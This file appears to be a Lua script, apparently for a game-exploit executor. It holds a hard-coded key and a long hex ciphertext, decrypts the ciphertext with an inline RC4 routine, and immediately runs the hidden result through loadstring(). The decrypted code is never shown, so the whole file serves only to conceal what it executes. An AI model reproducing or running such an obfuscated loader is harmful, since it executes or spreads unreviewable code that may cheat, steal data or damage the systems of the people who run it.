--[[ ⚓ El Capitan on top ]]
local k="4a10e9e11ddf6017c821ff2a384032efab797d1da81332a8b7a9907d8645a99a"
local d="8f9df2389be9fbaf233f377a28d89256152064be7449b71c22dd8a1c0b373615aec50af62a06c8945693ac0436907f3401ae032d8ed72295462d29ecce8b66e4108a38302cb5b43470168e96f8332d3693509e5c7968896505f2758f5ef16b92daddb825035b6d7065ecd7acff0c2635e41837aa46d771f3021406fa2822f87309de9b855396b81c9e09dc20fb2da6e6d9d1cdeb31bef829fe46ea7a47816cc8ed6c1d306810a52e08d90318e4210ee44442233acf666292193c34d805c8135b4bbf9b56f8c3e9c349d1676dfb08238a8fba877079018f00bd9f3336b66001dd1e19b3cb138eebefb8be8638f8ff72110eb07c0782ce88038032efdc5976d7b0fc21b820017a4fef8f68dec2643dc44455f2221e2bc1bcdaeb914787672833f37f8f28508bd5efdf75f3f0c810ddaaaa3a415f6658f59d866cb335498ce6cf0cfac03e050ad6c3b18d947c6bef2517b46c585cd95b939e3b068d23dde6b496e5166b7ffaebc6825693280027effcf2b536b3a19d6f280a47504100ff9e2600d2439e572d893e6a3c6f4cd62df032442a6dcc0ec1c839c051f943dfedf039f251f9fea7b146e90ea798675219f6549f76cd89ed9bdb8378b05d67bebbc6ef3d36346fbb359355ac579d2dc107935178f9ac1207de5da21f434526de2b5718b4fa7d3e2010ba714ec8f7f696a98ff1f344356a3b5097b97c68f10305eb70a0b5776096b0e311315d4743ba860487dde0fdb191ce5320f16731a35d3b19"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
